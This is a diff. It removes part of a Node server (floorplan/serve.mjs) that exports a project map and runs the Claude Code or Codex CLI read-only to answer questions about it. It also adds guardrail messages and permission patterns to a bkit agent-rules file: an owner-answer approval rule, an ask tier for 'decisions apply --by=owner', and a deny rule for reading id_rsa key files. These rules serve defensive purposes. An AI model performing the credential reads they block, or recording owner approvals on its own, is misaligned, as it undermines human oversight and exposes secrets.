-  ...(d.reason ? { reason: String(d.reason).slice(0, 1000) } : {}),
-  at: new Date().toISOString(),
-});
-
-// ---------- export: a copy of the map to share ----------
-// The same self-contained page, marked as exported: no Ask bar, no requests for Claude or Codex, no links into
-// this computer, and only the extras asked for. Used by the map's Export button and by --export.
-const EXPORT_PARTS = ['flows', 'notes', 'recent', 'health'];
-const EXPORT_DEFAULT = ['flows', 'notes'];
-const DATA_START = '<script>window.FLOORPLAN = ';
-function exportMap(include, extraFlows = []) {
-  const html = fs.readFileSync(path.join(here, 'index.html'), 'utf8');
-  const a = html.indexOf(DATA_START), b = html.indexOf(';</script>', a);
-  if (a < 0 || b < 0) throw Object.assign(new Error('This map is too old to export. Ask Claude or Codex to update the floorplan first.'), { plain: true });
-  const g = JSON.parse(html.slice(a + DATA_START.length, b));
-  const on = EXPORT_PARTS.filter((p) => include.includes(p));
-  const out = {
-    ...g,
-    // the remote can carry a sign-in token; the folder path is this computer's
-    meta: { ...g.meta, root: null, repos: (g.meta.repos || []).map(({ remote, ...r }) => r), exported: { at: new Date().toISOString(), include: on } },
-    flows: on.includes('flows') ? [...g.flows, ...extraFlows.filter((f) => !g.flows.some((x) => x.id === f.id))] : [],
-    tour: on.includes('flows') ? g.tour : [],
-    files: on.includes('notes') ? g.files : g.files.map(({ note, ...f }) => f),
-  };
-  if (!on.includes('recent')) delete out.recent;
-  if (!on.includes('health')) delete out.health;
-  // dismissals made since the last build travel with the copy (the page applies them; no reasons, which are notes to self)
-  else if (out.health) { const list = readDismissed().map(({ reason, ...d }) => d); if (list.length) out.health = { ...out.health, dismissed: list }; else delete out.health.dismissed; }
-  const json = JSON.stringify(out).replace(/<\/(script)/gi, '<\\/$1').replace(/\u2028/g, '\\u2028').replace(/\u2029/g, '\\u2029');
-  const slug = String(g.project?.name || '').toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-|-$/g, '') || 'floorplan';
-  return { html: html.slice(0, a + DATA_START.length) + json + html.slice(b), name: `${slug}-map.html`, include: on, plan: !!g.meta?.blueprint };
-}
-/** Flows requested from the map since it was last built, as the page sends them: checked and trimmed. */
-const cleanFlows = (list) => (Array.isArray(list) ? list : []).slice(0, 50)
-  .filter((f) => f && typeof f.id === 'string' && Array.isArray(f.steps))
-  .map((f) => ({
-    id: f.id.slice(0, 100), title: String(f.title || 'Flow').slice(0, 200), description: String(f.description || '').slice(0, 1000), custom: true,
-    steps: f.steps.slice(0, 60).filter((s) => s && typeof s.ref === 'string').map((s) => ({ ref: s.ref.slice(0, 300), note: String(s.note || '').slice(0, 2000) })),
-  }))
-  .filter((f) => f.steps.length >= 2);
-if (has('export')) {
-  const dest = opt('export');
-  const include = String(opt('include', EXPORT_DEFAULT.join(','))).split(',').map((s) => s.trim().toLowerCase());
-  try {
-    const x = exportMap(include);
-    const file = path.resolve(dest && !dest.startsWith('--') ? dest : path.join(here, x.name));
-    fs.writeFileSync(file, x.html);
-    console.log(`Exported the map to ${file}`);
-    const label = { flows: 'flows and the tour', notes: 'notes', recent: 'recent work', health: x.plan ? 'the design review' : 'the health check' };
-    console.log(`Includes: the map${x.include.map((p) => ', ' + label[p]).join('')}. One file that opens in any browser, with no Ask bar.`);
-    if (x.include.includes('health') && !x.plan) console.log('It includes the health check: which endpoints are open and where secrets sit in the code (never their values). Share it only with people you trust.');
-    process.exit(0);
-  } catch (e) { console.error(`✗ Couldn't export the map: ${e.message}`); process.exit(1); }
-}
-const wantPort = Number(opt('port', 4378));
-const idleExit = Number(opt('idle-exit', 0)) * 60000; // stop this long after the last tab closes (0 = never)
-const selfHash = crypto.createHash('sha1').update(fs.readFileSync(fileURLToPath(import.meta.url))).digest('hex').slice(0, 12);
-const model = opt('model', process.env.FLOORPLAN_MODEL || '');
-const token = crypto.randomBytes(16).toString('hex');
-const TYPES = { '.html': 'text/html; charset=utf-8', '.json': 'application/json', '.js': 'text/javascript', '.mjs': 'text/javascript', '.css': 'text/css', '.svg': 'image/svg+xml' };
-
-// ---------- find the CLI that answers: Claude Code or Codex ----------
-function which(cmd) {
-  try {
-    const out = execFileSync(process.platform === 'win32' ? 'where' : 'which', [cmd], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] });
-    return out.split(/\r?\n/).map((s) => s.trim()).filter(Boolean);
-  } catch { return []; }
-}
-/** Returns { cmd, args, path } to spawn, or null. Handles native installs, npm shims on Windows, and .js entry points. */
-function resolveCli(candidates, npmEntry) {
-  for (const c of candidates) {
-    if (!c || !fs.existsSync(c)) continue;
-    if (/\.(m?js)$/i.test(c)) return { cmd: process.execPath, args: [c], path: c };
-    if (/\.(cmd|bat|ps1)$/i.test(c) || (process.platform === 'win32' && !path.extname(c))) {
-      // npm shim: run its JS entry point with node directly (spawning .cmd files needs a shell)
-      const cli = path.join(path.dirname(c), 'node_modules', ...npmEntry);
-      if (fs.existsSync(cli)) return { cmd: process.execPath, args: [cli], path: c };
-      const exe = c.replace(/\.(cmd|bat|ps1)$/i, '.exe');
-      if (exe !== c && fs.existsSync(exe)) return { cmd: exe, args: [], path: exe };
-      // newer npm installs ship a real program inside the package (bin/claude.exe) and no JS entry point; the shim beside it can't be spawned
-      const pkgExe = path.join(path.dirname(c), 'node_modules', ...npmEntry.slice(0, 2), 'bin', path.basename(c).replace(/\.[^.]*$/, '') + '.exe');
-      if (fs.existsSync(pkgExe)) return { cmd: pkgExe, args: [], path: pkgExe };
-      continue;
-    }
-    return { cmd: c, args: [], path: c };
-  }
-  return null;
-}
-const HOME = process.env.HOME || process.env.USERPROFILE || '';
-const given = (name) => { const p = opt(name, process.env['FLOORPLAN_' + name.toUpperCase()]); return p ? [p] : null; };
-/** The Codex desktop app keeps its CLI in a versioned folder; newest first. */
-function codexApp() {
-  if (process.platform === 'darwin') return ['/Applications/Codex.app/Contents/Resources/codex'];
-  if (process.platform !== 'win32') return [];
-  const base = path.join(process.env.LOCALAPPDATA || '', 'OpenAI', 'Codex', 'bin');
-  try {
-    return fs.readdirSync(base).map((d) => path.join(base, d, 'codex.exe')).filter((f) => fs.existsSync(f))
-      .sort((a, b) => fs.statSync(b).mtimeMs - fs.statSync(a).mtimeMs);
-  } catch { return []; }
-}
-// The agents that can answer, one entry each: what it's called, where to get it, how to find its CLI, how to
-// run one request (run, below), and whether its answers are held to a schema (structured). Changing a
-// blueprint from the map needs that, so Change is offered only with a structured engine. schemaFile: the
-// CLI reads its schema from a file rather than the command line.
-const ENGINES = {
-  claude: {
-    name: 'Claude Code CLI', site: 'https://docs.claude.com/en/docs/claude-code', structured: true,
-    find: () => resolveCli(given('claude') || [
-      ...which('claude'),
-      path.join(HOME, '.local', 'bin', process.platform === 'win32' ? 'claude.exe' : 'claude'),
-      ...(process.platform === 'win32' ? [path.join(process.env.APPDATA || '', 'npm', 'claude.cmd')] : []),
-    ], ['@anthropic-ai', 'claude-code', 'cli.js']),
-    run: claudeRun,
-  },
-  codex: {
-    name: 'Codex', site: 'https://developers.openai.com/codex', structured: true, schemaFile: true,
-    find: () => resolveCli(given('codex') || [...which('codex'), ...codexApp()], ['@openai', 'codex', 'bin', 'codex.js']),
-    run: codexRun,
-  },
-};
-// --engine (or FLOORPLAN_ENGINE) decides; otherwise the agent that built the map, then the others in order
-const builtBy = (() => { try { return JSON.parse(fs.readFileSync(path.join(here, 'graph.json'), 'utf8')).meta?.agent; } catch { return null; } })();
-const asked = opt('engine', process.env.FLOORPLAN_ENGINE);
-const isEngine = (k) => typeof k === 'string' && Object.hasOwn(ENGINES, k);
-const want = isEngine(asked) ? asked : isEngine(builtBy) ? builtBy : 'claude';
-let engine = null, cli = null;
-for (const k of isEngine(asked) ? [asked] : [want, ...Object.keys(ENGINES).filter((k) => k !== want)]) { cli = ENGINES[k].find(); if (cli) { engine = k; break; } }
-const canChange = !engine || ENGINES[engine].structured;
-// Started from inside a Claude Code or Codex session? Don't let the CLI think it's nested in it.
-function cliEnv() {
-  const env = { ...process.env };
-  for (const k of Object.keys(env)) if (/^CLAUDE_?CODE_(SESSION|ENTRYPOINT|CHILD|MESSAGING|HOST|SDK)|^CLAUDECODE$|^CODEX_(THREAD_ID|SESSION_ID|TOOL_CALL_ID|CI$|SANDBOX)/.test(k)) delete env[k];
-  return env;
-}
-let version = null;
-if (cli) { try { version = execFileSync(cli.cmd, [...cli.args, '--version'], { encoding: 'utf8', timeout: 15000, stdio: ['ignore', 'pipe', 'ignore'], windowsHide: true }).trim(); } catch {} }
-
-// The page, the graph, and the instructions and answer schema (from query.mjs's inlined graph-query
-// code). Loaded at start and again whenever the map is rebuilt.
-const inject = `<script>window.FLOORPLAN_SERVER=${JSON.stringify({ token, cli: !!cli, engine, want, version, model: model || null, change: canChange })};</script>`;
-let page, G, core, MODES;
-function load() {
-  const html = fs.readFileSync(path.join(here, 'index.html'), 'utf8');
-  const g = JSON.parse(fs.readFileSync(path.join(here, 'graph.json'), 'utf8'));
-  const coreSrc = fs.readFileSync(path.join(here, 'query.mjs'), 'utf8').split('// ---- cli ----')[0];
-  const c = new Function(`${coreSrc.replace(/^import .*$/gm, '')}; return { FLOORPLAN_ANSWER_SCHEMA, FLOORPLAN_FLOW_SCHEMA, FLOORPLAN_CHANGE_SCHEMA, floorplanAskInstructions, floorplanFlowInstructions, floorplanChangeInstructions, createGraphQuery };`)();
-  c.q = c.createGraphQuery(g);
-  page = html.replace('</head>', inject + '</head>');
-  G = g; core = c;
-  // kinds of request: a question (answer + board), a new guided flow, and for a blueprint, a change to the
-  // plan. Codex reads its schema from a file.
-  MODES = {
-    ask: { instructions: core.floorplanAskInstructions(G, 'cli'), schema: core.FLOORPLAN_ANSWER_SCHEMA, file: path.join(here, '.cache', 'answer-schema.json') },
-    flow: { instructions: core.floorplanFlowInstructions(G, 'cli'), schema: core.FLOORPLAN_FLOW_SCHEMA, file: path.join(here, '.cache', 'flow-schema.json') },
-    ...(G.meta?.blueprint && canChange ? { change: { instructions: core.floorplanChangeInstructions(G), schema: core.FLOORPLAN_CHANGE_SCHEMA, file: path.join(here, '.cache', 'change-schema.json') } } : {}),
-  };
-  if (ENGINES[engine]?.schemaFile) {
-    fs.mkdirSync(path.join(here, '.cache'), { recursive: true });
-    for (const m of Object.values(MODES)) fs.writeFileSync(m.file, JSON.stringify(strict(m.schema)));
-  }
-}
-/** OpenAI structured outputs want every property required and nothing extra; optional lists just come back empty. */
-function strict(s) {
-  if (s?.type === 'object' && s.properties) return { ...s, properties: Object.fromEntries(Object.entries(s.properties).map(([k, v]) => [k, strict(v)])), required: Object.keys(s.properties), additionalProperties: false };
-  if (s?.type === 'array') return { ...s, items: strict(s.items) };
-  return s;
-}
-load();
-
-// ---------- open tabs: live reload, and idle shutdown ----------
-const tabs = new Set();
-let lastTab = Date.now();
-const broadcast = (event, data = {}) => { for (const t of tabs) t.write(`event: ${event}\ndata: ${JSON.stringify(data)}\n\n`); };
-let reloadTimer = null;
-fs.watchFile(path.join(here, 'index.html'), { interval: 1000 }, (cur, prev) => {
-  if (cur.mtimeMs === prev.mtimeMs) return;
-  // build writes several files; wait for it to finish, and keep serving the old map if the new one is half-written
-  clearTimeout(reloadTimer);
-  reloadTimer = setTimeout(() => { try { load(); broadcast('reload'); console.log('map rebuilt: reloaded open tabs'); } catch {} }, 800);
-});
-if (idleExit) setInterval(() => { if (!tabs.size && !running.size && Date.now() - lastTab > idleExit) process.exit(0); }, 60000).unref();
-const flowsFile = path.join(here, 'custom-flows.json');
-const readFlows = () => { try { return JSON.parse(fs.readFileSync(flowsFile, 'utf8')).flows || []; } catch { return []; } };
-
-// ---------- Floorplan Cloud waitlist (opt-in) ----------
-// The map may ask, once, whether you want an email when Floorplan Cloud launches. Nothing is sent unless
-// you click "Notify me", and then only the email you see in the box and whether it's for you or a team.
-// Where it goes: a small Cloud Run service that adds it to a Google Sheet (docs/privacy-and-security.md
-// links its code). Your answer (joined, later,
-// never) is kept in ~/.floorplan/settings.json so every project's map remembers it.
-// FLOORPLAN_NO_PROMPTS=1 turns the question off.
-const WAITLIST_URL = process.env.FLOORPLAN_WAITLIST_URL || 'https://floorplan-waitlist-690500262396.us-central1.run.app/';
-const settingsFile = path.join(process.env.HOME || process.env.USERPROFILE || here, '.floorplan', 'settings.json');
-const readSettings = () => { try { return JSON.parse(fs.readFileSync(settingsFile, 'utf8')); } catch { return {}; } };
-function saveCloud(cloud) {
-  try { fs.mkdirSync(path.dirname(settingsFile), { recursive: true }); fs.writeFileSync(settingsFile, JSON.stringify({ ...readSettings(), cloud }, null, 2) + '\n'); } catch {}
-}
-function cloudPrompt() {
-  if (!WAITLIST_URL || /^(1|true|yes)$/i.test(process.env.FLOORPLAN_NO_PROMPTS || '')) return false;
-  const c = readSettings().cloud || {};
-  return !c.status || (c.status === 'later' && Date.now() > Date.parse(c.until || 0));
-}
-/** The email of the claude.ai account Claude Code is signed in with, or null (API key, Bedrock, not signed in). */
-function claudeEmail() {
-  if (engine !== 'claude') return null;
-  try {
-    const out = execFileSync(cli.cmd, [...cli.args, 'auth', 'status', '--json'], { encoding: 'utf8', timeout: 15000, stdio: ['ignore', 'pipe', 'ignore'], windowsHide: true, env: cliEnv() });
-    const email = JSON.parse(out).email;
-    return typeof email === 'string' && EMAIL.test(email) ? email : null;
-  } catch { return null; }
-}
-// starts with a letter or digit, so a spreadsheet never reads it as a formula
-const EMAIL = /^[A-Za-z0-9][^\s@]{0,63}@[^\s@]+\.[^\s@]{2,}$/;
-async function joinWaitlist(body) {
-  const email = String(body.email || '').trim();
-  const use = body.use === 'team' ? 'team' : 'solo';
-  if (!WAITLIST_URL) return { ok: false, error: 'not_configured' };
-  if (email.length > 254 || !EMAIL.test(email)) return { ok: false, error: 'bad_email' };
-  try {
-    const r = await fetch(WAITLIST_URL, { method: 'POST', headers: { 'Content-Type': 'text/plain' }, body: JSON.stringify({ email, use }), redirect: 'follow', signal: AbortSignal.timeout(20000) });
-    const out = await r.json().catch(() => ({}));
-    if (!r.ok || !out.ok) return { ok: false, error: out.error || 'send_failed' };
-  } catch { return { ok: false, error: 'send_failed' }; }
-  saveCloud({ status: 'joined', at: new Date().toISOString() });
-  return { ok: true };
-}
-
-// ---------- asking ----------
-const nameFor = (id) => { try { return core.q.brief(id)?.name || id; } catch { return id; } };
-const running = new Map();
-const rel = (p) => String(p || '').replace(/\\/g, '/').replace(root.replace(/\\/g, '/') + '/', '');
-/** A shell command, in words: map lookups by name, then searches, file reads and listings. */
-function describeCommand(command) {
-  let c = String(command || '');
-  // Codex wraps each command in a shell: bash -lc '…' or powershell.exe -Command "…"
-  const wrapped = /\s-(?:l?c|Command)\s+(["'])([\s\S]*)\1\s*$/i.exec(c);
-  if (wrapped) c = wrapped[2].replace(/\\(["'])/g, '$1');
-  const cmds = c.split(/\s*(?:&&|;|\|\|?)\s*/).filter(Boolean);
-  // agents often chain several lookups in one command; describe each one, by name
-  const parts = cmds.map((x) => /query\.mjs\s+(\w+)\s*(.*)$/.exec(x)).filter(Boolean);
-  if (parts.length) {
-    const one = ([, cmd, rest]) => {
-      const a = rest.replace(/--\w+\s+\S+/g, '').replace(/["']/g, '').trim();
-      return { overview: 'Reading the map overview', find: a ? `Searching the map for "${a}"` : 'Searching the map', show: `Looking at ${a.split(/\s+/).map(nameFor).join(', ')}`, path: `Tracing a path ${a.split(/\s+/).map(nameFor).join(' → ')}` }[cmd] || 'Querying the map';
-    };
-    return parts.slice(0, 2).map(one).join(' · ') + (parts.length > 2 ? ` (+${parts.length - 2} more)` : '');
-  }
-  const first = cmds[0] || '';
-  if (/^(rg|grep|git grep|Select-String|findstr)\b/i.test(first) && !/\s--files\b/.test(first)) {
-    const pat = /\s(["'])(.+?)\1/.exec(first)?.[2] || /\s(?:-Pattern\s+)?([^\s-][^\s]*)/i.exec(first.replace(/^\S+(\s+-\S+)*/, ''))?.[1];
-    return pat ? `Searching code for "${pat}"` : 'Searching code';
-  }
-  if (/^(rg\s.*--files|ls|dir|Get-ChildItem|gci|find|tree)\b/i.test(first)) return 'Listing files';
-  if (/^(cat|type|Get-Content|gc|sed|head|tail|nl|more|less)\b/i.test(first)) {
-    const file = [...first.matchAll(/[\w@.\\/-]+\.\w{1,6}\b/g)].map((m) => m[0]).pop();
-    return file ? `Reading ${rel(file)}` : 'Reading a file';
-  }
-  return 'Running a command';
-}
-function describeTool(name, input = {}) {
-  if (name === 'Bash') return describeCommand(input.command);
-  // a long result the CLI saved to read back in parts lives outside the project
-  if (name === 'Read') return /[\\/]tool-results[\\/]/.test(input.file_path || '') ? 'Reading the rest of a long file' : `Reading ${rel(input.file_path)}`;
-  if (name === 'Grep') return `Searching code for "${input.pattern}"`;
-  if (name === 'Glob') return `Listing ${input.pattern}`;
-  return name;
-}
-function parseAnswer(ev) {
-  if (ev.structured_output && typeof ev.structured_output === 'object') return ev.structured_output;
-  const t = String(ev.result || '');
-  const fence = /```(?:json)?\s*([\s\S]*?)```/.exec(t);
-  for (const cand of [t, fence?.[1], t.slice(t.indexOf('{'), t.lastIndexOf('}') + 1)]) { try { const v = JSON.parse(cand); if (v && typeof v === 'object') return v; } catch {} }
-  return { title: 'Answer', answer: t, items: [] };
-}
-const failCode = (msg) => /not logged in|logged out|\/login|log ?in again|sign in|authenticat|unauthori[sz]ed|\b401\b/i.test(msg) ? 'not_logged_in'
-  : /usage limit|rate limit|too many requests|\b429\b/i.test(msg) ? 'rate_limited' : 'cli_error';
-// Claude Code: `claude -p` with read-only tools, answering in the schema; follow-ups resume its session
-function claudeRun(body, mode) {
-  const args = [...cli.args, '-p', '--output-format', 'stream-json', '--verbose',
-    '--json-schema', JSON.stringify(mode.schema), '--append-system-prompt', mode.instructions,
-    '--tools', 'Read,Grep,Glob,Bash', '--allowedTools', 'Bash(node floorplan/query.mjs:*)', 'Read', 'Grep', 'Glob'];
-  if (body.session) args.push('--resume', String(body.session));
-  if (model) args.push('--model', model);
-  return {
-    args, input: String(body.question || '').slice(0, 4000),
-    onEvent(ev, out) {
-      if (ev.type === 'assistant') for (const c of ev.message?.content || []) if (c.type === 'tool_use') out.progress(describeTool(c.name, c.input));
-      if (ev.type !== 'result') return;
-      if (ev.is_error) out.fail(String(ev.result || ev.subtype || 'Claude Code reported an error'));
-      else out.answer({ ...parseAnswer(ev), session: ev.session_id });
-    },
-  };
-}
-// Codex: `codex exec` in its read-only sandbox, answering in the schema. Runs are ephemeral (nothing lands
-// in the person's Codex history), so a follow-up carries the last few questions and answers with it.
-const convos = new Map();
-function codexRun(body, mode) {
-  const session = convos.has(body.session) ? body.session : crypto.randomBytes(8).toString('hex');
-  const turns = convos.get(session) || [];
-  const question = String(body.question || '').slice(0, 4000);
-  const earlier = turns.length ? `\n\nEarlier in this conversation:\n${turns.map((t) => `Q: ${t.q}\nA: ${t.a}`).join('\n\n')}` : '';
-  const args = [...cli.args, 'exec', '--json', '--sandbox', 'read-only', '--skip-git-repo-check', '--ephemeral',
-    '--output-schema', mode.file, '-C', root];
-  if (model) args.push('--model', model);
-  args.push('-');
-  let last = '', error = '';
-  return {
-    args, input: `${mode.instructions}${earlier}\n\nThe question:\n${question}`,
-    onEvent(ev, out) {
-      if (ev.type === 'item.started' && ev.item?.type === 'command_execution') out.progress(describeCommand(ev.item.command));
-      if (ev.type === 'item.completed' && ev.item?.type === 'agent_message') last = String(ev.item.text || '');
-      if (ev.type === 'error') error = String(ev.message || error);
-      if (ev.type === 'turn.failed') out.fail(String(ev.error?.message || error || 'Codex reported an error'));
-      if (ev.type === 'turn.completed') {
-        const a = parseAnswer({ result: last });
-        convos.set(session, [...turns, { q: question.slice(0, 500), a: String(a.answer || '').slice(0, 1500) }].slice(-4));
-        out.answer({ ...a, session });
-      }
-    },
-    lastError: () => error,
-  };
-}
-const CLOSED = Symbol('closed'); // the browser went away mid-request
-/** Runs the agent once for a request and resolves with its answer, streaming progress through `send`. */
-function runAgent(res, send, body) {
-  return new Promise((resolve, reject) => {
-    const run = ENGINES[engine].run(body, MODES[body.mode] || MODES.ask);
-    const child = spawn(cli.cmd, run.args, { cwd: root, env: cliEnv(), stdio: ['pipe', 'pipe', 'pipe'], windowsHide: true });
-    const id = crypto.randomBytes(6).toString('hex');
-    running.set(id, child);
-    send('start', { id });
-    child.stdin.end(run.input);
-    let buf = '', stderr = '', done = false;
-    // working out and writing a whole updated plan has long stretches with nothing to report: say so after a quiet spell
-    let quiet = null, said = '';
-    const say = (text) => { if (!done && text !== said) { said = text; send('progress', { text }); } };
-    const hush = () => { clearTimeout(quiet); if (body.mode === 'change' && !done) quiet = setTimeout(() => say('Working on the updated plan'), 12000); };
-    const out = {
-      progress: (text) => { if (!done) { say(text); hush(); } },
-      answer: (data) => { if (!done) { done = true; clearTimeout(quiet); resolve(data); } },
-      fail: (message) => { if (!done) { done = true; clearTimeout(quiet); reject(new Error(message)); } },
-    };
-    hush();
-    child.stdout.on('data', (d) => {
-      buf += d;
-      let nl;
-      while ((nl = buf.indexOf('\n')) >= 0) {
-        const line = buf.slice(0, nl).trim(); buf = buf.slice(nl + 1);
-        if (!line) continue;
-        let ev; try { ev = JSON.parse(line); } catch { continue; }
-        run.onEvent(ev, out);
-      }
-    });
-    child.stderr.on('data', (d) => { stderr = (stderr + d).slice(-2000); });
-    child.on('error', (e) => out.fail(e.message));
-    child.on('close', (code) => {
-      running.delete(id);
-      out.fail(run.lastError?.() || stderr.trim() || `${engine} exited with code ${code}`);
-    });
-    // the browser went away (closed tab, Stop): don't leave the CLI working. Note req 'close' fires as soon as
-    // the body is read, so watch the response instead.
-    res.on('close', () => { if (!done) { done = true; clearTimeout(quiet); child.kill(); reject(CLOSED); } });
-  });
-}
-function ask(req, res, body) {
-  res.writeHead(200, { 'Content-Type': 'text/event-stream', 'Cache-Control': 'no-store', Connection: 'keep-alive' });
-  const send = (event, data) => { if (!res.writableEnded) res.write(`event: ${event}\ndata: ${JSON.stringify(data)}\n\n`); };
-  if (!cli) { send('failure', { code: 'cli_missing', message: `${ENGINES[want].name} not found.` }); return res.end(); }
-  if (body.mode === 'change') return changePlan(res, send, body);
-  runAgent(res, send, body)
-    .then((a) => send('answer', a), (e) => { if (e !== CLOSED) send('failure', { code: failCode(e.message), message: e.message }); })
-    .finally(() => res.end());
-}
-
-// ---------- changing a blueprint from the map ----------
-// The agent stays read-only: it returns the whole updated plan.json and architecture.json, and this server
-// checks them with the skill's plan.mjs and build.mjs (build.mjs records where they are), saves them and
-// redraws the map, which reloads every open tab. Each change keeps the files it replaced, for Undo.
-const historyDir = path.join(here, '.cache', 'history');
-const PLAN_FILES = ['plan.json', 'architecture.json', 'recent-work.json'];
-let changing = false;
-function snapshot() {
-  const dir = path.join(historyDir, Date.now().toString(36));
-  fs.mkdirSync(dir, { recursive: true });
-  for (const f of PLAN_FILES) if (fs.existsSync(path.join(here, f))) fs.copyFileSync(path.join(here, f), path.join(dir, f));
-  for (const old of fs.readdirSync(historyDir).sort().slice(0, -20)) fs.rmSync(path.join(historyDir, old), { recursive: true, force: true });
-  return dir;
-}
-function restore(dir) {
-  for (const f of PLAN_FILES) { const from = path.join(dir, f), to = path.join(here, f); if (fs.existsSync(from)) fs.copyFileSync(from, to); else fs.rmSync(to, { force: true }); }
-}
-/** Runs one of the skill's scripts on this project; throws with its output when it fails. */
-function skillScript(name, ...args) {
-  let dir;
-  try { dir = JSON.parse(fs.readFileSync(path.join(here, '.cache', 'skill.json'), 'utf8')).dir; } catch {}
-  if (!dir || !fs.existsSync(path.join(dir, 'scripts', name))) throw new Error('This map’s server can’t find the Floorplan scripts. Ask Claude Code or Codex to update the floorplan once, then try again.');
-  try { return execFileSync(process.execPath, [path.join(dir, 'scripts', name), root, ...args], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true, timeout: 120000 }); }
-  catch (e) { throw Object.assign(new Error(String(e.stdout || '') + String(e.stderr || '') || e.message), { checks: true }); }
-}
-/** The "  - …" lines under the scripts' "✗ N error(s)" heading (warnings follow under "!"). */
-function problems(text) {
-  const out = [];
-  let inErrors = false;
-  for (const l of String(text || '').split('\n')) {
-    if (/^✗/.test(l)) inErrors = true;
-    else if (/^\S/.test(l)) inErrors = false;
-    else if (inErrors && /^\s+- /.test(l)) out.push(l.trim().slice(2));
-  }
-  return out;
-}
-/** Checks and saves an updated plan. Returns { ok, undo } or { errors } with nothing changed. */
-function applyChange(data, request, lastTry) {
-  const parse = (name, text) => { try { const v = JSON.parse(String(text || '')); return v && typeof v === 'object' && !Array.isArray(v) ? v : null; } catch { return null; } };
-  const plan = parse('plan', data.plan), arch = parse('architecture', data.architecture);
-  if (!plan || !arch) return { errors: [`${!plan ? 'plan' : 'architecture'} isn't a complete JSON object`] };
-  const snap = snapshot();
-  const write = (f, v) => fs.writeFileSync(path.join(here, f), JSON.stringify(v, null, 2) + '\n');
-  try {
-    write('plan.json', plan);
-    write('architecture.json', arch);
-    const items = (Array.isArray(data.changes) ? data.changes : []).filter((c) => c && typeof c.ref === 'string').map((c) => ({ ref: c.ref, change: c.change === 'changed' ? 'changed' : 'new', note: String(c.note || '') }));
-    // the Recent work panel shows plain text: the summary's first paragraph, without Markdown marks
-    const plain = String(data.summary || '').split(/\n\s*\n/)[0].replace(/\*\*|__|`/g, '').replace(/\s+/g, ' ').trim();
-    write('recent-work.json', { updatedAt: new Date().toISOString(), tasks: [{ title: String(data.title || 'Changed the plan').slice(0, 80), request, summary: plain, status: 'planned, not built', items }] });
-    skillScript('plan.mjs');
-    const check = skillScript('build.mjs', '--check');
-    const unassigned = +(/(\d+) unassigned/.exec(check)?.[1] || 0);
-    if (unassigned && !lastTry) throw Object.assign(new Error(''), { checks: true, list: [`${unassigned} planned file(s) fall under no node's paths in architecture.json (add or widen globs)`] });
-    skillScript('build.mjs', '--no-claude-md');
-    return { ok: true, undo: path.basename(snap) };
-  } catch (e) {
-    restore(snap);
-    fs.rmSync(snap, { recursive: true, force: true });
-    try { skillScript('plan.mjs'); } catch {}
-    if (!e.checks) throw e;
-    return { errors: e.list || problems(e.message).slice(0, 12).concat(problems(e.message).length ? [] : [e.message.trim().split('\n').pop()]) };
-  }
-}
-async function changePlan(res, send, body) {
-  const request = String(body.question || '').slice(0, 4000);
-  if (!MODES.change) { send('failure', { code: 'cli_error', message: G.meta?.blueprint ? `${ENGINES[engine].name} can't change a plan from the map.` : 'Only a blueprint can be changed from the map.' }); return res.end(); }
-  if (changing) { send('failure', { code: 'busy', message: 'Another change to this plan is still being made. Try again when it’s done.' }); return res.end(); }
-  changing = true;
-  let session, errors = null;
-  try {
-    for (let attempt = 0; attempt < 2; attempt++) {
-      const question = errors
-        ? `Your updated plan didn't pass the checks, so nothing was saved:\n${errors.map((e) => `- ${e}`).join('\n')}\n\nFix these and reply again with the complete files. The request was: ${request}`
-        : request;
-      const data = await runAgent(res, send, { question, session, mode: 'change' });
-      session = data.session || session;
# 165 more lines of floorplan/serve.mjs not shown

### .bkit/instructions.md
diff --git a/.bkit/instructions.md b/.bkit/instructions.md
index 0e6116ccb..38d45bbee 100644
--- a/.bkit/instructions.md
+++ b/.bkit/instructions.md
@@ -9951,7 +9951,7 @@ Blocked by bkit ${label} guardrails: ${v.what}. ${v.fix}${v.table === "hard" ? `
 ### guardrails-ask
 
 - hook: Guardrails
-- fires: Production-tier shell command (`gh release delete`); the only tier that prompts where a host can, a deny on Codex
+- fires: Production-tier shell command (`gh release delete`); a deny on Codex
 - hosts: All five
 - source: `.bkit/core/hooks/guardrails-advice.js` `composeAdvice`
 
@@ -9960,6 +9960,18 @@ bkit guardrails: this is a production command (${v.what}). The rule is in .agent
 Command: ${shown}
 ```
 
+### guardrails-ask-owner-answer
+
+- hook: Guardrails
+- fires: The owner-answer row (`bkit decisions apply --by=owner`) on Claude Code and Cursor, the text the host's Allow prompt carries
+- hosts: Claude Code, Cursor
+- source: `.bkit/core/hooks/guardrails-advice.js` `composeAdvice`
+
+```text
+bkit guardrails: this command records an answer as the owner (${v.what}). Only the owner approves it: allow it only if the owner gave this answer in the chat.
+Command: ${shown}
+```
+
 ### guardrails-refuse-once
 
 - hook: Guardrails
@@ -10095,6 +10107,17 @@ NEVER run this while uncommitted or unpushed work could be lost. Commit or push
 The guard cannot tell which checkout this acts on (a `cd`, `-C`, `GIT_DIR` or `GIT_WORK_TREE` it cannot resolve), so it counts as at risk. Run this git step as a call of its own, with a literal path to a folder that exists: `git -C /path/to/checkout ...`.
 ```
 
+### guardrails-owner-answer-chain
+
+- hook: Guardrails
+- fires: An owner answer joined in one command to a production, refused-once, secret-read, fetch or analysis-limit hit, as the fix text of a deny
+- hosts: All five
+- source: `.bkit/core/hooks/guardrails-tiers.js` `classifyShell`
+
+```text
+Run the owner answer as a call of its own, with no other command in the same call.
+```
+
 ### guardrails-production-deny
 
 - hook: Guardrails
@@ -10360,17 +10383,249 @@ Read(./**/id_rsa)
 ### ask-decisions-owner
 
 - tier: ask
-- count: 8
-
-```text
-Bash(*decisions apply --by=owner)
-Bash(*decisions apply --by=owner *)
-Bash(*decisions apply * --by=owner)
-Bash(*decisions apply * --by=owner *)
-Bash(*decisions apply --by owner)
-Bash(*decisions apply --by owner *)
-Bash(*decisions apply * --by owner)
-Bash(*decisions apply * --by owner *)
+- count: 240
+
+```text
+Bash(bkit decisions apply --by=owner)
+Bash(bkit decisions apply --by=owner *)
+Bash(bkit decisions apply * --by=owner)
+Bash(bkit decisions apply * --by=owner *)
+Bash(bkit decisions apply --by owner)
+Bash(bkit decisions apply --by owner *)
+Bash(bkit decisions apply * --by owner)
+Bash(bkit decisions apply * --by owner *)
+Bash(./*/bkit decisions apply --by=owner)
+Bash(./*/bkit decisions apply --by=owner *)
+Bash(./*/bkit decisions apply * --by=owner)
+Bash(./*/bkit decisions apply * --by=owner *)
